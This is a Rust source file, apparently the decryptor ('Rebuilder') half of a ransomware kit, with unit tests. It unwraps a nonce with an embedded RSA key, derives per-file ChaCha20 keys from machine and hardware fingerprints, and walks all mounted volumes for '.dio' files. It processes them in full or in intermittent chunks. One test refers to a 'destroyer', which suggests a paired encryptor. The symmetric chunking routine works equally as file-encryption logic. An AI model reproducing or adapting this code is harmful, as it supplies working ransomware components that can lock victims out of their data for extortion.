mod helper;

use chacha20::{
    ChaCha20,
    cipher::{KeyIvInit, StreamCipher, StreamCipherSeek},
};
use rsa::{Oaep, RsaPrivateKey, pkcs8::DecodePrivateKey};
use sha2::{Digest, Sha256};
use std::io::{Read, Seek, SeekFrom, Write};
use std::path::{Path, PathBuf};

include!(concat!(env!("OUT_DIR"), "/rsa_private.rs"));

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum DecryptionMode {
    Full,
    PartialSmallChunks,
    PartialLargeChunks,
}

impl DecryptionMode {
    fn get(size_bytes: u64) -> Self {
        let mb = size_bytes / (1024 * 1024);
        match mb {
            0..=2 => Self::Full,
            3..=10 => Self::PartialSmallChunks,
            _ => Self::PartialLargeChunks,
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq)]
struct Rebuilder {
    private_key: &'static str,
    nonce: [u8; 12],
    machine_identifier: String,
    machine_hardware_id: String,
    gen_file_extension: String,
}

impl Rebuilder {
    fn new(
        private_key: &'static str,
        gen_file_extension: String,
    ) -> Result<Self, Box<dyn std::error::Error>> {
        let fallback = helper::files_io::fallback_file()
            .ok_or("Could not determine the fallback recovery file")?;
        let wrapped = std::fs::read(&fallback).map_err(|e| {
            format!(
                "Could not read recovery payload at {}: {e}",
                fallback.display()
            )
        })?;
        let private_key =
            RsaPrivateKey::from_pkcs8_pem(private_key).map_err(|_| "Invalid RSA private key")?;
        let plaintext = private_key
            .decrypt(Oaep::new::<Sha256>(), &wrapped)
            .map_err(|_| "RSA-OAEP recovery payload decryption failed")?;
        let payload = String::from_utf8(plaintext)?;
        let (machine_identifier, nonce_hex) = payload
            .split_once(':')
            .ok_or("Malformed recovery payload")?;
        let nonce_bytes = hex::decode(nonce_hex)?;
        if nonce_bytes.len() != 12 {
            return Err("Recovery payload contains an invalid 12-byte nonce".into());
        }
        let mut nonce = [0u8; 12];
        nonce.copy_from_slice(&nonce_bytes);
        let machine_hardware_id = device_fingerprint::generate();
        if machine_hardware_id.is_empty() {
            return Err("Could not determine this machine's hardware fingerprint".into());
        }

        Ok(Self {
            private_key: rsa_private_key(),
            nonce,
            machine_identifier: machine_identifier.to_string(),
            machine_hardware_id,
            gen_file_extension,
        })
    }

    fn derive_file_key(&self, file: &Path, nonce: &[u8; 12]) -> [u8; 32] {
        let suffix = format!(".{}", self.gen_file_extension.trim_start_matches('.'));
        let path_str = file.to_string_lossy();
        let canonical = path_str
            .strip_suffix(&suffix)
            .unwrap_or(&path_str)
            .to_lowercase();

        let mut hasher = Sha256::new();
        hasher.update(self.machine_identifier.as_bytes());
        hasher.update(self.machine_hardware_id.as_bytes());
        hasher.update(nonce);
        hasher.update(canonical.as_bytes());
        let out = hasher.finalize();
        let mut key = [0u8; 32];
        key.copy_from_slice(&out);
        key
    }

    fn decrypt_file(&self, file: &Path) -> Result<PathBuf, Box<dyn std::error::Error>> {
        let suffix = format!(".{}", self.gen_file_extension.trim_start_matches('.'));
        let path_str = file.to_string_lossy();
        let original_path = path_str
            .strip_suffix(&suffix)
            .map(PathBuf::from)
            .ok_or_else(|| format!("File does not have the expected {suffix} suffix"))?;

        let metadata = std::fs::metadata(file)?;
        if !metadata.is_file() {
            return Err(format!("Not a regular file: {}", file.display()).into());
        }
        let file_size = metadata.len();

        let mut mode = DecryptionMode::get(file_size);
        if let Some(original_extension) = original_path
            .extension()
            .and_then(|extension| extension.to_str())
        {
            let original_extension = format!(".{}", original_extension.to_lowercase());
            if [".txt", ".log", ".csv"].contains(&original_extension.as_str()) {
                mode = DecryptionMode::Full;
            }
        }

        if original_path.exists() {
            return Err(format!(
                "Refusing to overwrite existing file: {}",
                original_path.display()
            )
            .into());
        }

        let mut output = std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .open(&original_path)
            .map_err(|error| {
                format!(
                    "Could not create recovered file {}: {error}",
                    original_path.display()
                )
            })?;
        let copy_result = (|| -> Result<(), std::io::Error> {
            let mut input = std::fs::File::open(file)?;
            std::io::copy(&mut input, &mut output)?;
            output.sync_all()
        })();
        drop(output);
        if let Err(error) = copy_result {
            return Err(Self::remove_incomplete_output(&original_path, error));
        }

        let key = self.derive_file_key(file, &self.nonce);
        if let Err(error) =
            Self::apply_decryption(&original_path, &key, &self.nonce, file_size, &mode)
        {
            return Err(Self::remove_incomplete_output(&original_path, error));
        }
        std::fs::remove_file(file).map_err(|error| {
            format!(
                "Recovered copy created at {}, but could not remove encrypted source {}: {error}",
                original_path.display(),
                file.display()
            )
        })?;
        Ok(original_path)
    }

    fn remove_incomplete_output(path: &Path, error: std::io::Error) -> Box<dyn std::error::Error> {
        match std::fs::remove_file(path) {
            Ok(()) => format!("Recovery failed; incomplete output removed: {error}").into(),
            Err(cleanup_error) => format!(
                "Recovery failed: {error}; could not remove incomplete output {}: {cleanup_error}",
                path.display()
            )
            .into(),
        }
    }

    fn run(&self) -> Result<(), Box<dyn std::error::Error>> {
        let mut recovered = 0usize;
        let mut failed = 0usize;

        for root in helper::finder::collect_roots() {
            println!("Searching {} for .dio files", root.display());
            for file in helper::finder::walk_volume(&root, vec!["*.dio".to_string()]) {
                match self.decrypt_file(&file) {
                    Ok(recovered_path) => {
                        println!("Recovered copy: {}", recovered_path.display());
                        recovered += 1;
                    }
                    Err(error) => {
                        eprintln!("{}: {error}", file.display());
                        failed += 1;
                    }
                }
            }
        }

        println!("Recovered {recovered} file(s); {failed} failed or skipped.");
        Ok(())
    }

    fn apply_decryption(
        file: &Path,
        key: &[u8; 32],
        nonce: &[u8; 12],
        file_size: u64,
        mode: &DecryptionMode,
    ) -> Result<(), std::io::Error> {
        let mut f = std::fs::OpenOptions::new()
            .read(true)
            .write(true)
            .open(file)?;

        let chunks: Vec<(u64, usize)> = match mode {
            DecryptionMode::Full => vec![(0, file_size as usize)],
            DecryptionMode::PartialSmallChunks => {
                let cs = 32 * 1024u64;
                vec![
                    (0, cs.min(file_size) as usize),
                    (
                        (file_size / 4).min(file_size.saturating_sub(cs)),
                        cs.min(file_size) as usize,
                    ),
                    (
                        (file_size / 2).min(file_size.saturating_sub(cs)),
                        cs.min(file_size) as usize,
                    ),
                ]
            }
            DecryptionMode::PartialLargeChunks => {
                let cs = 64 * 1024u64;
                let mut chunks = Vec::with_capacity(5);
                for pct in [0u64, 20, 40, 60, 80] {
                    let offset = (file_size * pct / 100).min(file_size.saturating_sub(cs));
                    chunks.push((offset, cs.min(file_size) as usize));
                }
                chunks
            }
        };

        let mut cipher = ChaCha20::new(key.into(), nonce.into());
        let mut buffer = vec![0u8; 64 * 1024];

        for (offset, len) in chunks {
            if len == 0 || offset >= file_size {
                continue;
            }
            let len = len.min((file_size - offset) as usize);
            if len == 0 {
                continue;
            }

            // Process the range in buffer-sized blocks. `cipher.seek` keeps
            // the keystream aligned with the absolute file offset.
            let mut processed = 0usize;
            while processed < len {
                let block_len = (len - processed).min(buffer.len());
                let position = offset + processed as u64;

                f.seek(SeekFrom::Start(position))?;
                f.read_exact(&mut buffer[..block_len])?;
                cipher.seek(position);
                cipher.apply_keystream(&mut buffer[..block_len]);
                f.seek(SeekFrom::Start(position))?;
                f.write_all(&buffer[..block_len])?;

                processed += block_len;
            }
        }

        f.flush()?;
        Ok(())
    }
}

fn main() {
    println!("Starting recovery across mounted volumes.");
    let private_key = rsa_private_key();
    match Rebuilder::new(private_key, ".dio".to_string()) {
        Ok(rebuilder) => {
            if let Err(error) = rebuilder.run() {
                eprintln!("Error during recovery: {error}");
                std::process::exit(1);
            }
        }
        Err(error) => {
            eprintln!("Failed to initialize Rebuilder: {error}");
            std::process::exit(1);
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn temporary_directory() -> PathBuf {
        let directory = std::env::temp_dir().join(format!(
            "rebuilder-test-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .unwrap()
                .as_nanos()
        ));
        std::fs::create_dir(&directory).unwrap();
        directory
    }

    #[test]
    fn derives_key_with_destroyer_hardware_fingerprint() {
        let nonce = std::array::from_fn(|index| index as u8);
        let rebuilder = Rebuilder {
            private_key: "",
            nonce,
            machine_identifier: "00112233445566778899aabbccddeeff".to_string(),
            machine_hardware_id: "hwid-test".to_string(),
            gen_file_extension: ".dio".to_string(),
        };
        let file = Path::new(r"C:\Users\Alice\Documents\report.docx.dio");

        assert_eq!(
            hex::encode(rebuilder.derive_file_key(file, &nonce)),
            "0c08ca9f65ef28955b9ff49639ef4fb236510f2c52396970af35faf515330f8b"
        );
    }

    #[test]
    fn decrypts_copy_and_removes_encrypted_source_after_success() {
        let directory = temporary_directory();
        let encrypted_path = directory.join("report.txt.dio");
        let recovered_path = directory.join("report.txt");
        let plaintext = b"recovery test contents";
        let nonce = [7u8; 12];
        let rebuilder = Rebuilder {
            private_key: "",
            nonce,
            machine_identifier: "test-machine".to_string(),
            machine_hardware_id: "test-hardware".to_string(),
            gen_file_extension: ".dio".to_string(),
        };

        let key = rebuilder.derive_file_key(&encrypted_path, &nonce);
        let mut ciphertext = plaintext.to_vec();
        let mut cipher = ChaCha20::new((&key).into(), (&nonce).into());
        cipher.apply_keystream(&mut ciphertext);
        std::fs::write(&encrypted_path, &ciphertext).unwrap();

        rebuilder.decrypt_file(&encrypted_path).unwrap();

        assert_eq!(std::fs::read(&recovered_path).unwrap(), plaintext);
        assert!(!encrypted_path.exists());
        std::fs::remove_dir_all(directory).unwrap();
    }

    #[test]
    fn refuses_to_overwrite_and_keeps_encrypted_source_unchanged() {
        let directory = temporary_directory();
        let encrypted_path = directory.join("report.txt.dio");
        let recovered_path = directory.join("report.txt");
        let ciphertext = b"do not modify this source";
        let existing = b"keep existing output";
        std::fs::write(&encrypted_path, ciphertext).unwrap();
        std::fs::write(&recovered_path, existing).unwrap();
        let rebuilder = Rebuilder {
            private_key: "",
            nonce: [7u8; 12],
            machine_identifier: "test-machine".to_string(),
            machine_hardware_id: "test-hardware".to_string(),
            gen_file_extension: ".dio".to_string(),
        };

        assert!(rebuilder.decrypt_file(&encrypted_path).is_err());
        assert_eq!(std::fs::read(&encrypted_path).unwrap(), ciphertext);
        assert_eq!(std::fs::read(&recovered_path).unwrap(), existing);
        std::fs::remove_dir_all(directory).unwrap();
    }
}
